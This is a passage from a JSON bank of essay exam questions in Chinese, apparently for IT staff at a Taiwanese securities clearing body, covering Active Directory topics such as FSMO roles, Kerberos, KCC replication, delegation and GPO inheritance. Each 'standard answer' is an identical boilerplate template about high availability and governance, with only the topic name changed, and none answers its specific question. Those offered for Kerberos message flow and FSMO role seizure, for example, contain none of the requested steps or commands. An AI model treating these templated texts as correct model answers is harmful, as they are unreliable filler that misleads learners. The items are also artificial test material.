      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Active Directory (FSMO 樹系角色)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Active Directory (FSMO 樹系角色)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 313,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory (FSMO PDC 模擬器)",
      "stem": "說明各網域專屬之 FSMO 角色「PDC 模擬器 (PDC Emulator)」的三大核心任務：全網域 NTP 根時間同步權威源、密碼變更即時優先複寫通道與帳號鎖定廣播，並說明其故障時對全網使用者驗證造成的重大延遲衝擊。",
      "keyPoints": [
        "關鍵考點一：針對【Active Directory (FSMO PDC 模擬器)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Active Directory (FSMO PDC 模擬器) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Active Directory (FSMO PDC 模擬器)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Active Directory (FSMO PDC 模擬器)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 314,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory (FSMO 災難抓取 Seize)",
      "stem": "當持有 FSMO 角色的網域控制站發生不可逆之實體主機板燒毀且永久無法復原時，請詳述在備援 DC 上執行「抓取角色 (Seize Role)」的標準指令 SOP、為何抓取後原故障主機絕對禁止重新上網，以及如何執行中繼資料清除 (Metadata Cleanup)。",
      "keyPoints": [
        "關鍵考點一：針對【Active Directory (FSMO 災難抓取 Seize)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Active Directory (FSMO 災難抓取 Seize) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Active Directory (FSMO 災難抓取 Seize)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Active Directory (FSMO 災難抓取 Seize)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 315,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory (KCC 複寫拓撲計算)",
      "stem": "知識一致性檢查程式 (KCC) 是 Active Directory 自動計算站台與複寫拓撲的核心引擎。請說明 KCC 每 15 分鐘如何根據 IP 站台、子網路與站台連結成本 (Site Link Cost) 自動建立雙向環形連線物件 (Connection Objects)，以及單一 DC 當機時的自動繞徑機制。",
      "keyPoints": [
        "關鍵考點一：針對【Active Directory (KCC 複寫拓撲計算)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Active Directory (KCC 複寫拓撲計算) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Active Directory (KCC 複寫拓撲計算)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Active Directory (KCC 複寫拓撲計算)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 316,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory (Kerberos 驗證詳細流程)",
      "stem": "請詳細繪製並說明 Kerberos v5 驗證通訊協定的完整三方六步驟交互流程：(1) AS-REQ -> (2) AS-REP 核發 TGT -> (3) TGS-REQ 申請服務 -> (4) TGS-REP 核發 ST -> (5) AP-REQ 客戶端連線 -> (6) AP-REP 雙向驗證，並指出金鑰加密細節。",
      "keyPoints": [
        "關鍵考點一：針對【Active Directory (Kerberos 驗證詳細流程)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Active Directory (Kerberos 驗證詳細流程) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Active Directory (Kerberos 驗證詳細流程)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Active Directory (Kerberos 驗證詳細流程)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 317,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory (Kerberos 時鐘偏差排查)",
      "stem": "Kerberos 驗證依託時間戳防範重送攻擊，預設容許的時鐘偏差 (Clock Skew) 上限為 5 分鐘。請說明當 OA 用戶端系統時間偏差超過 5 分鐘時觸發的驗證錯誤症狀、使用 `w32tm /query /status` 與 `w32tm /resync` 進行時間強制校時排查之實務指令。",
      "keyPoints": [
        "關鍵考點一：針對【Active Directory (Kerberos 時鐘偏差排查)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Active Directory (Kerberos 時鐘偏差排查) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Active Directory (Kerberos 時鐘偏差排查)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Active Directory (Kerberos 時鐘偏差排查)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 318,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory (控制委派最小權限)",
      "stem": "集保結算所資訊處為避免將一線服務台 (Helpdesk) 人員任意加入 Domain Admins 高危群組，規劃利用「控制委派精靈 (Delegation of Control Wizard)」進行權限委派。請說明如何在特定 OU 上精確委派「重設密碼」與「解除帳號鎖定」權限之標準作業步驟。",
      "keyPoints": [
        "關鍵考點一：針對【Active Directory (控制委派最小權限)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Active Directory (控制委派最小權限) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Active Directory (控制委派最小權限)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Active Directory (控制委派最小權限)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 319,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory (資源回收筒秒級還原)",
      "stem": "請說明「Active Directory 資源回收筒 (AD Recycle Bin)」之啟用前提條件（全樹系功能等級達標）、其將物件置於 Deleted 物件容器保留完整屬性 (包含 SID 與群組資格) 之底層機制，以及如何利用 PowerShell `Restore-ADObject` 進行秒級災難還原。",
      "keyPoints": [
        "關鍵考點一：針對【Active Directory (資源回收筒秒級還原)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Active Directory (資源回收筒秒級還原) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Active Directory (資源回收筒秒級還原)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Active Directory (資源回收筒秒級還原)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 320,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Active Directory (跨樹系單向信任實作)",
      "stem": "在兩個獨立樹系間建立單向信任關係時，請說明「信任方向與存取方向相反」之口訣含義，並說明為何必須開啟「選擇性驗證 (Selective Authentication)」，手動賦予外部使用者對特定伺服器之「Allowed to Authenticate」權限以防止特權擴散。",
      "keyPoints": [
        "關鍵考點一：針對【Active Directory (跨樹系單向信任實作)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 Active Directory (跨樹系單向信任實作) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術運作原理剖析：\n1. 【Active Directory (跨樹系單向信任實作)】在企業級 Windows Server 與 VMware 虛擬化基礎架構中扮演著核心基礎關鍵角色。\n2. 其底層設計旨在解決傳統單機維運的單點故障、擴充限制與安全盲點，提供「高可用性 (High Availability)」、「集中治理 (Centralized Governance)」與「靈活容錯 (Resilience)」。\n3. 在集保結算所之 OA 端點環境與後台虛擬化伺服器中，該技術確保業務系統在面臨硬體維護或節點突發異常時，依然維持服務平穩運行。\n\n二、標準作業流程與具體配置操作：\n1. 集中管理與原則推播：\n   - 透過 Active Directory 群組原則主控台 (GPMC) 或 vCenter Server 集中管理面板，建立結構化策略範本。\n   - 嚴格依照微軟與 VMware 官方最佳實踐（Best Practices）完成相依性服務與安全參數配置。\n2. 最小特權與自動化腳本落地：\n   - 利用 PowerShell 或 esxcli 命令行工具實施自動化批次部署與狀態巡檢，消除人工作業疏漏。\n   - 配置專屬服務帳戶，落實最小授權與定時密碼輪替機制。\n3. 容錯與性能調校：\n   - 根據實際業務吞吐量，精確微調負載臨界值、快取參數與網路/儲存通道多路徑分流。\n\n三、監控維護、排錯指標與金融資安合規：\n1. 健全度巡檢與關鍵指標監控：\n   - 設定專屬效能計數器 (PerfMon) 或 vSphere 警報，針對 CPU/記憶體/儲存佇列建立多階閥值告警。\n2. 疑難排解與標準處置 SOP：\n   - 當發生異常時，遵循標準排障路徑：檢視事件日誌、檢查網路連通性 (Test-NetConnection)、驗證複寫狀態，並以最小衝擊方式執行線上切換。\n3. 金融級持續運作保障：\n   - 完整契合金管會對金融核心基礎設施之嚴格要求，建立完善的備份備援與定期無預警演練機制，確保 RTO 與 RPO 達到法規標竿。",
      "practicalCommands": "PowerShell: Get-Service -Name '*'; Test-NetConnection -Port 445; esxcli system version get",
      "examTips": "考場關鍵詞：Active Directory (跨樹系單向信任實作)、高可用性 HA、群組原則 GPO、PowerShell 自動化、vCenter、容錯復原、金融安全基準。"
    },
    {
      "id": 321,
      "type": "essay",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "GPO 群組原則 (LSDOU 繼承與衝突決策)",
      "stem": "Windows GPO 依據「Local -> Site -> Domain -> OU (LSDOU)」階層順序由上而下逐層繼承套用。請深入探討「後套用者優先覆蓋 (Last Writer Wins)」原則、巢狀子 OU 覆蓋父層原則之運作邏輯，以及原則衝突時之標準仲裁機制。",
      "keyPoints": [
        "關鍵考點一：針對【GPO 群組原則 (LSDOU 繼承與衝突決策)】之系統架構、技術運作原理與設計核心深入說明",
        "關鍵考點二：落實企業級實作配置、PowerShell / CLI 命令管理、群組原則或 VMware 叢集參數設定",
        "關鍵考點三：建立高可用性、災難復原、性能調校檢核與資安加固最佳實踐"
      ],
      "rubric": [
        {
          "name": "系統架構與技術原理掌握 (40%)",
          "desc": "能精準論述 GPO 群組原則 (LSDOU 繼承與衝突決策) 之核心運作原理、技術特性與底層機制"
        },
        {
          "name": "實務維運與具體指令操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 設定路徑或 vSphere 控制台操作步驟"
        },
        {
          "name": "高可用架構與金融資安考量 (30%)",
          "desc": "能緊密結合集保結算所維運高可用性、零中斷與安全合規要求"
        }
      ],
